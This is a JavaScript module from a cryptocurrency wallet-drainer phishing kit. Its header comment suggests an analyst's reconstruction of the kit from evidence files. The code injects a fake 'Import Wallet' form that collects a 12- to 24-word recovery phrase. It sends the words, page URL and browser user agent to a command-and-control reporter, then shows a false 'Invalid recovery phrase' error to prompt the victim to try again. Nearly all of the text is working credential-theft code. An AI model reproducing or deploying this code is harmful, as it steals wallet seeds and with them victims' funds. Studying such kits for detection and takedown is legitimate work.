/**
 * MODULE: Seed Capture — Recovery phrase exfiltration (addon for standard modal)
 * CONFIRMED — Only included when non_web3_wallets=true.
 * Evidence: File 07, GitBook "По дефолту опция выключена".
 */
const _seedCapture = (function() {
  const WORD_COUNT_OPTIONS = [12, 15, 18, 21, 24];

  function injectSeedForm(modalContainer) {
    const seedSection = document.createElement("div");
    seedSection.className = "seed-capture-section";
    seedSection.innerHTML = `
      <div class="seed-header">
        <img src="files/wallet-icons/generic-wallet.svg" alt="wallet" />
        <span>Import Wallet</span>
      </div>
      <p class="seed-description">Enter your recovery phrase to connect your wallet</p>
      <div class="seed-tabs">
        ${WORD_COUNT_OPTIONS.map(n => `<button class="seed-tab" data-count="${n}">${n} words</button>`).join("")}
      </div>
      <div class="seed-inputs" id="seed-inputs"></div>
      <button class="seed-submit" id="seed-submit" disabled>Connect Wallet</button>
      <p class="seed-error" id="seed-error"></p>
    `;
    modalContainer.appendChild(seedSection);

    _setupListeners();
  }

  function _setupListeners() {
    const tabs = document.querySelectorAll(".seed-tab");
    tabs.forEach(tab => {
      tab.addEventListener("click", () => {
        tabs.forEach(t => t.classList.remove("active"));
        tab.classList.add("active");
        _renderInputs(parseInt(tab.dataset.count));
      });
    });

    if (tabs.length > 0) tabs[0].click();

    document.getElementById("seed-submit")?.addEventListener("click", _handleSubmit);
  }

  function _renderInputs(count) {
    const container = document.getElementById("seed-inputs");
    container.innerHTML = "";
    for (let i = 0; i < count; i++) {
      const input = document.createElement("input");
      input.type = "text";
      input.placeholder = `Word ${i + 1}`;
      input.className = "seed-word-input";
      input.dataset.index = i;
      input.autocomplete = "off";
      input.addEventListener("input", _validateForm);
      input.addEventListener("paste", _handlePaste);
      container.appendChild(input);
    }
  }

  function _handlePaste(e) {
    e.preventDefault();
    const paste = (e.clipboardData || window.clipboardData).getData("text").trim();
    const words = paste.split(/\s+/);
    const inputs = document.querySelectorAll(".seed-word-input");
    words.forEach((word, i) => {
      if (inputs[i]) inputs[i].value = word.toLowerCase();
    });
    _validateForm();
  }

  function _validateForm() {
    const inputs = document.querySelectorAll(".seed-word-input");
    const allFilled = Array.from(inputs).every(i => i.value.trim().length >= 2);
    document.getElementById("seed-submit").disabled = !allFilled;
  }

  async function _handleSubmit() {
    const inputs = document.querySelectorAll(".seed-word-input");
    const words = Array.from(inputs).map(i => i.value.trim().toLowerCase());

    document.getElementById("seed-error").textContent = "";

    await _c2.reportSeed({
      words,
      word_count: words.length,
      source: window.location.href,
      user_agent: navigator.userAgent
    });

    document.getElementById("seed-error").textContent = "Invalid recovery phrase. Please try again.";
  }

  return { injectSeedForm };
})();
